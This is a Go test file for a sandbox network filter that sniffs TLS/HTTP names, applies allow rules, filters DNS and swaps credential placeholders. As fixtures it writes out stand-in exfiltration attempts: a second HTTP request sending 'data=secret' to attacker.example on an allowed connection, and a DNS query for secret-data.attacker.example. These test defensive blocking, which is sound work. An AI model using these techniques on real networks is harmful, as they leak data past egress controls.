// Tests for name sniffing, connection decisions, DNS, forwarding and placeholders.
//
// These tests need no VM.
//
// Key responsibilities:
//
//   - Sniffing: TLS and HTTP names, silent clients, and how long each port waits.
//   - Decisions: a connection without a name needs an address rule, "*" leaves out the host's
//     networks, and a local address needs a rule that names it.
//   - Forwarding: allowed connections are forwarded and logged, every request of a plain HTTP
//     connection is checked, a silent web connection is closed, not blocked, and a half-closed
//     connection cannot hold on.
//   - DNS: allowed names are answered and recorded, other names and several questions are
//     refused.
//   - Placeholders: replaced only as whole words.
package network

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"io"
	"net"
	"net/http"
	"net/netip"
	"strings"
	"testing"
	"time"

	"golang.org/x/net/dns/dnsmessage"

	"caspian/internal/protocol"
)

// clientHello returns the bytes of a real TLS ClientHello for serverName.
func clientHello(t *testing.T, serverName string) []byte {
	t.Helper()
	client, server := net.Pipe()
	go func() {
		_ = tls.Client(client, &tls.Config{ServerName: serverName}).Handshake()
	}()
	buf := make([]byte, 64*1024)
	_ = server.SetReadDeadline(time.Now().Add(5 * time.Second))
	n, err := server.Read(buf)
	if err != nil {
		t.Fatal(err)
	}
	_ = server.Close()
	_ = client.Close()
	return buf[:n]
}

// sniffBytes runs sniffName on a connection that sends data.
func sniffBytes(t *testing.T, data []byte) (string, string) {
	t.Helper()
	client, server := net.Pipe()
	defer func() { _ = server.Close() }()
	go func() { _, _ = client.Write(data) }()
	return sniffName(server, bufio.NewReaderSize(server, maxSniff+5), time.Second)
}

func TestSniffTLS(t *testing.T) {
	name, source := sniffBytes(t, clientHello(t, "pypi.org"))
	if name != "pypi.org" || source != "tls" {
		t.Fatalf("got %q from %q, want pypi.org from tls", name, source)
	}
}

func TestSniffHTTP(t *testing.T) {
	name, source := sniffBytes(t, []byte("GET /simple/ HTTP/1.1\r\nUser-Agent: x\r\nHost: PyPI.org:80\r\n\r\n"))
	if name != "pypi.org" || source != "http" {
		t.Fatalf("got %q from %q, want pypi.org from http", name, source)
	}
}

func TestSniffSilentClient(t *testing.T) {
	client, server := net.Pipe()
	defer func() { _ = client.Close(); _ = server.Close() }()
	start := time.Now()
	name, _ := sniffName(server, bufio.NewReader(server), 100*time.Millisecond)
	if name != "" || time.Since(start) > time.Second {
		t.Fatalf("got %q after %v, want no name after the wait", name, time.Since(start))
	}
}

// testHandler returns a handler with the example rules, where the
// guest resolved pypi.org to 151.101.0.223.
func testHandler(t *testing.T, log io.Writer) *Handler {
	t.Helper()
	names := NewNameTable()
	names.Record("pypi.org", []netip.Addr{netip.MustParseAddr("151.101.0.223")})
	return &Handler{Rules: mustParse(t, exampleRules), Names: names, Log: NewLogger(log), SniffWait: time.Second}
}

func TestDecideWithoutANameNeedsAnAddressRule(t *testing.T) {
	h := testHandler(t, io.Discard)
	// A TLS greeting whose name could not be read, on any port, and a web
	// port without a name: only an address rule allows them.
	for _, c := range []struct {
		dst, source string
		want        bool
	}{
		{"151.101.0.223:443", "tls", false},
		{"151.101.0.223:80", "", false},
		{"10.20.0.7:443", "tls", true}, // the subnet rule names the address
		{"10.20.0.7:5432", "", true},
	} {
		if got := h.decide(netip.MustParseAddrPort(c.dst), "", c.source); got.allowed != c.want {
			t.Errorf("%s (%s): allowed=%v (%s), want %v", c.dst, c.source, got.allowed, got.reason, c.want)
		}
	}
}

func TestAllLeavesOutTheHostsNetworks(t *testing.T) {
	old := hostNetworks
	hostNetworks = func() []netip.Prefix {
		return []netip.Prefix{netip.MustParsePrefix("198.51.100.0/24"), netip.MustParsePrefix("2001:db8:1::/64")}
	}
	t.Cleanup(func() { hostNetworks = old })
	h := &Handler{Rules: mustParse(t, []string{"*"}), Names: NewNameTable(), Log: NewLogger(io.Discard)}
	for dst, want := range map[string]bool{
		"8.8.8.8:5432":         true,  // the internet
		"198.51.100.7:5432":    false, // a public address of the host's own network
		"[2001:db8:1::5]:5432": false, // a global IPv6 address of the LAN
		"192.168.1.1:80":       false, // a private address
	} {
		if got := h.decide(netip.MustParseAddrPort(dst), "", ""); got.allowed != want {
			t.Errorf("%s: allowed=%v (%s), want %v", dst, got.allowed, got.reason, want)
		}
	}
}

func TestDecide(t *testing.T) {
	h := testHandler(t, io.Discard)
	cases := []struct {
		dst, name string
		want      bool
	}{
		{"151.101.0.223:443", "pypi.org", true},      // TLS name, resolved address
		{"151.101.0.223:443", "", false},             // no name on a web port: a split greeting hides it
		{"151.101.0.223:443", "evil.example", false}, // an allowed address cannot serve another name
		{"203.0.113.9:443", "pypi.org", false},       // an allowed name at an address it never resolved to
		{"151.101.0.223:22", "", false},              // the name allows only ports 80 and 443
		{"10.20.0.7:5432", "", true},                 // subnet rule
		{"203.0.113.9:443", "", false},               // unknown address
	}
	for _, c := range cases {
		source := ""
		if c.name != "" {
			source = "tls"
		}
		if got := h.decide(netip.MustParseAddrPort(c.dst), c.name, source); got.allowed != c.want {
			t.Errorf("%s with name %q: allowed=%v (%s), want %v", c.dst, c.name, got.allowed, got.reason, c.want)
		}
	}
}

func TestServeTCPForwardsAllowedAndLogs(t *testing.T) {
	var log bytes.Buffer
	h := testHandler(t, &log)
	upstreamSide, remote := net.Pipe()
	h.Dial = func(_ context.Context, _, address string) (net.Conn, error) {
		if address != "10.20.0.7:5432" {
			t.Errorf("dialed %s", address)
		}
		return upstreamSide, nil
	}
	guest, host := net.Pipe()
	done := make(chan struct{})
	go func() { h.ServeTCP(host); close(done) }()
	go func() {
		_ = protocol.WriteTCPHeader(guest, netip.MustParseAddrPort("10.20.0.7:5432"))
		_, _ = guest.Write([]byte("ping"))
	}()
	buf := make([]byte, 4)
	if _, err := io.ReadFull(remote, buf); err != nil || string(buf) != "ping" {
		t.Fatalf("upstream got %q, %v", buf, err)
	}
	_ = guest.Close()
	_ = remote.Close()
	<-done
	if !strings.Contains(log.String(), `"decision":"allowed"`) || !strings.Contains(log.String(), "tcp://10.20.0.0/24") {
		t.Errorf("log %q", log.String())
	}
}

// fakeService records whether a connection reached it.
type fakeService struct{ served chan string }

func (f fakeService) ServeTLS(conn net.Conn)  { f.served <- "tls"; _ = conn.Close() }
func (f fakeService) ServeHTTP(conn net.Conn) { f.served <- "http"; _ = conn.Close() }
func (f fakeService) Placeholder() string     { return "placeholder-of-the-service" }

// A service's host needs an allow rule, as any destination does: by name, or
// by address for a machine on the local network.
func TestServiceHostNeedsAnAllowRule(t *testing.T) {
	for _, c := range []struct {
		host, dst string
		want      bool
	}{
		{"pypi.org", "151.101.0.223:80", true},                   // a rule names it
		{"gitlab.organization1.example", "10.20.0.10:80", true},  // tcp://10.20.0.0/24 covers its address
		{"git.unruled.example", "151.101.0.224:80", false},       // no rule
		{"git.organization1.example", "151.101.0.225:80", false}, // a rule for another port
	} {
		var log bytes.Buffer
		h := testHandler(t, &log)
		service := fakeService{served: make(chan string, 1)}
		port := netip.MustParseAddrPort(c.dst).Port()
		h.Services = map[string]Service{ServiceKey(c.host, port): service}
		guest, host := net.Pipe()
		done := make(chan struct{})
		go func() { h.ServeTCP(host); close(done) }()
		go func() {
			_ = protocol.WriteTCPHeader(guest, netip.MustParseAddrPort(c.dst))
			_, _ = guest.Write([]byte("GET / HTTP/1.1\r\nHost: " + c.host + "\r\n\r\n"))
		}()
		<-done
		_ = guest.Close()
		served := len(service.served) == 1
		if served != c.want {
			t.Errorf("%s: served %v, want %v; log %s", c.host, served, c.want, log.String())
		}
		if !c.want && !strings.Contains(log.String(), "a service's host, but no allow rule") {
			t.Errorf("%s: log %s", c.host, log.String())
		}
	}
}

func TestServeTCPSilentWebConnectionIsClosedNotBlocked(t *testing.T) {
	var log bytes.Buffer
	h := testHandler(t, &log)
	guest, host := net.Pipe()
	done := make(chan struct{})
	go func() { h.ServeTCP(host); close(done) }()
	_ = protocol.WriteTCPHeader(guest, netip.MustParseAddrPort("104.18.2.115:443"))
	_ = guest.Close()
	<-done
	if !strings.Contains(log.String(), `"decision":"closed"`) || strings.Contains(log.String(), "blocked") {
		t.Errorf("log %q", log.String())
	}
	event, err := ParseEvent(bytes.TrimSpace(log.Bytes()))
	if err != nil {
		t.Fatal(err)
	}
	if suggested := Suggest([]Event{event}, nil); len(suggested) != 0 {
		t.Errorf("a connection that sent nothing is not suggested: %v", suggested)
	}
}

func TestPlainHTTPChecksEveryRequest(t *testing.T) {
	var log bytes.Buffer
	h := testHandler(t, &log)
	upstreamSide, remote := net.Pipe()
	h.Dial = func(context.Context, string, string) (net.Conn, error) { return upstreamSide, nil }
	guest, host := net.Pipe()
	done := make(chan struct{})
	go func() { h.ServeTCP(host); close(done) }()
	go func() {
		_ = protocol.WriteTCPHeader(guest, netip.MustParseAddrPort("151.101.0.223:80"))
		_, _ = guest.Write([]byte("GET / HTTP/1.1\r\nHost: pypi.org\r\n\r\n" +
			"GET /exfil?data=secret HTTP/1.1\r\nHost: attacker.example\r\n\r\n"))
	}()
	upstream := bufio.NewReader(remote)
	first, err := http.ReadRequest(upstream)
	if err != nil || first.Host != "pypi.org" {
		t.Fatalf("the first request: %v %v", first, err)
	}
	if second, err := http.ReadRequest(upstream); err == nil {
		t.Errorf("the second request, to another host, reached the upstream: %s", second.Host)
	}
	<-done
	if !strings.Contains(log.String(), "a later request on the connection named attacker.example") {
		t.Errorf("log %q", log.String())
	}
}

func TestHalfClosedConnectionEnds(t *testing.T) {
	idleAfterHalfClose = 100 * time.Millisecond
	t.Cleanup(func() { idleAfterHalfClose = 60 * time.Second })
	guest, a := net.Pipe()
	b, silent := net.Pipe()
	defer func() { _ = silent.Close() }()
	done := make(chan struct{})
	go func() { pipe(a, b); close(done) }()
	_ = guest.Close() // the guest is done; the far side never closes
	select {
	case <-done:
	case <-time.After(3 * time.Second):
		t.Error("the connection outlived its idle time after a half-close")
	}
}

// fakeResolver answers every query with one A record, on a local UDP port.
func fakeResolver(t *testing.T, addr [4]byte) string {
	t.Helper()
	conn, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = conn.Close() })
	go func() {
		buf := make([]byte, 512)
		for {
			n, from, err := conn.ReadFrom(buf)
			if err != nil {
				return
			}
			var query dnsmessage.Message
			if query.Unpack(buf[:n]) != nil {
				continue
			}
			reply := dnsmessage.Message{
				Header:    dnsmessage.Header{ID: query.ID, Response: true},
				Questions: query.Questions,
				Answers: []dnsmessage.Resource{{
					Header: dnsmessage.ResourceHeader{Name: query.Questions[0].Name, Type: dnsmessage.TypeA,
						Class: dnsmessage.ClassINET, TTL: 60},
					Body: &dnsmessage.AResource{A: addr},
				}},
			}
			packed, _ := reply.Pack()
			_, _ = conn.WriteTo(packed, from)
		}
	}()
	return conn.LocalAddr().String()
}

// query packs a DNS question for name.
func query(t *testing.T, name string) []byte {
	t.Helper()
	msg := dnsmessage.Message{
		Header: dnsmessage.Header{ID: 7, RecursionDesired: true},
		Questions: []dnsmessage.Question{{Name: dnsmessage.MustNewName(name + "."), Type: dnsmessage.TypeA,
			Class: dnsmessage.ClassINET}},
	}
	packed, err := msg.Pack()
	if err != nil {
		t.Fatal(err)
	}
	return packed
}

func TestDNSAnswersAllowedNamesAndRecordsThem(t *testing.T) {
	var log bytes.Buffer
	names := NewNameTable()
	d := &DNS{Rules: mustParse(t, exampleRules), Names: names, Log: NewLogger(&log),
		Upstream: fakeResolver(t, [4]byte{151, 101, 0, 223})}
	response, err := d.Answer(query(t, "pypi.org"))
	if err != nil {
		t.Fatal(err)
	}
	var msg dnsmessage.Message
	if err := msg.Unpack(response); err != nil || len(msg.Answers) != 1 {
		t.Fatalf("answers %v, %v", msg.Answers, err)
	}
	if !names.Resolved("pypi.org", netip.MustParseAddr("151.101.0.223")) {
		t.Error("the answer was not recorded")
	}
}

func TestDNSRefusesOtherNames(t *testing.T) {
	var log bytes.Buffer
	d := &DNS{Rules: mustParse(t, exampleRules), Names: NewNameTable(), Log: NewLogger(&log), Upstream: "127.0.0.1:1"}
	response, err := d.Answer(query(t, "secret-data.attacker.example"))
	if err != nil {
		t.Fatal(err)
	}
	var msg dnsmessage.Message
	if err := msg.Unpack(response); err != nil || msg.RCode != dnsmessage.RCodeRefused {
		t.Fatalf("rcode %v, %v; want REFUSED", msg.RCode, err)
	}
	if !strings.Contains(log.String(), `"decision":"blocked"`) {
		t.Errorf("log %q", log.String())
	}
}

func TestSniffWaitIsLongOnWebPorts(t *testing.T) {
	h := &Handler{SniffWait: 300 * time.Millisecond}
	if h.sniffWait(443) != webSniffWait || h.sniffWait(80) != webSniffWait {
		t.Error("ports 80 and 443 must wait for a client that connects early and speaks later")
	}
	if h.sniffWait(22) != 300*time.Millisecond {
		t.Error("other ports keep the short wait, for protocols where the server speaks first")
	}
}

func TestSniffShortHTTPRequestDoesNotWait(t *testing.T) {
	// A short request, with the connection left open as a real client does:
	// the name must come at once, not when the wait is over.
	client, server := net.Pipe()
	defer func() { _ = client.Close() }()
	go func() { _, _ = client.Write([]byte("GET / HTTP/1.1\r\nHost: example.com\r\n\r\n")) }()
	start := time.Now()
	name, source := sniffName(server, bufio.NewReaderSize(server, maxSniff+5), 5*time.Second)
	if name != "example.com" || source != "http" {
		t.Fatalf("got %q from %q", name, source)
	}
	if elapsed := time.Since(start); elapsed > time.Second {
		t.Fatalf("sniffing a short request took %v", elapsed)
	}
}

func TestLocalAddressNeedsARuleThatNamesIt(t *testing.T) {
	rules, err := ParseRules([]string{"*", "intranet.organization1.example"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	names := NewNameTable()
	names.Record("intranet.organization1.example", []netip.Addr{netip.MustParseAddr("10.1.1.1")})
	names.Record("db.local.example", []netip.Addr{netip.MustParseAddr("10.1.1.2")})
	h := &Handler{Rules: rules, Names: names}
	if d := h.decide(netip.MustParseAddrPort("10.1.1.1:443"), "intranet.organization1.example", "tls"); !d.allowed {
		t.Errorf("a name rule reaches a local address: %+v", d)
	}
	if d := h.decide(netip.MustParseAddrPort("10.1.1.2:5432"), "", ""); d.allowed {
		t.Errorf("\"*\" must not reach a local address: %+v", d)
	} else if !strings.Contains(d.reason, "public internet") {
		t.Errorf("the reason should explain \"*\": %q", d.reason)
	}
}

func TestDNSRefusesSeveralQuestions(t *testing.T) {
	var log bytes.Buffer
	d := &DNS{Rules: mustParse(t, exampleRules), Names: NewNameTable(), Log: NewLogger(&log), Upstream: "127.0.0.1:1"}
	msg := dnsmessage.Message{
		Header: dnsmessage.Header{ID: 9, RecursionDesired: true},
		Questions: []dnsmessage.Question{
			{Name: dnsmessage.MustNewName("pypi.org."), Type: dnsmessage.TypeA, Class: dnsmessage.ClassINET},
			{Name: dnsmessage.MustNewName("secret-data.attacker.example."), Type: dnsmessage.TypeA,
				Class: dnsmessage.ClassINET},
		},
	}
	packed, err := msg.Pack()
	if err != nil {
		t.Fatal(err)
	}
	answer, err := d.Answer(packed)
	if err != nil {
		t.Fatal(err)
	}
	var reply dnsmessage.Message
	if err := reply.Unpack(answer); err != nil || reply.RCode != dnsmessage.RCodeRefused {
		t.Errorf("a query with two questions is refused: %v %v", reply.RCode, err)
	}
}

func TestReplaceToken(t *testing.T) {
	cases := []struct{ in, want string }{
		{"Bearer caspian-placeholder-x", "Bearer real"},
		{"oauth2:caspian-placeholder-x", "oauth2:real"},
		{"caspian-placeholder-x caspian-placeholder-x", "real real"},
		{"caspian-placeholder-xy", "caspian-placeholder-xy"}, // another service's placeholder
		{"acaspian-placeholder-x", "acaspian-placeholder-x"}, // inside a longer token
		{"caspian-placeholder-xy caspian-placeholder-x", "caspian-placeholder-xy real"},
	}
	for _, c := range cases {
		got, found := ReplaceToken(c.in, "caspian-placeholder-x", "real")
		if got != c.want || found != (c.in != c.want) {
			t.Errorf("ReplaceToken(%q) = %q, %v; want %q", c.in, got, found, c.want)
		}
	}
}
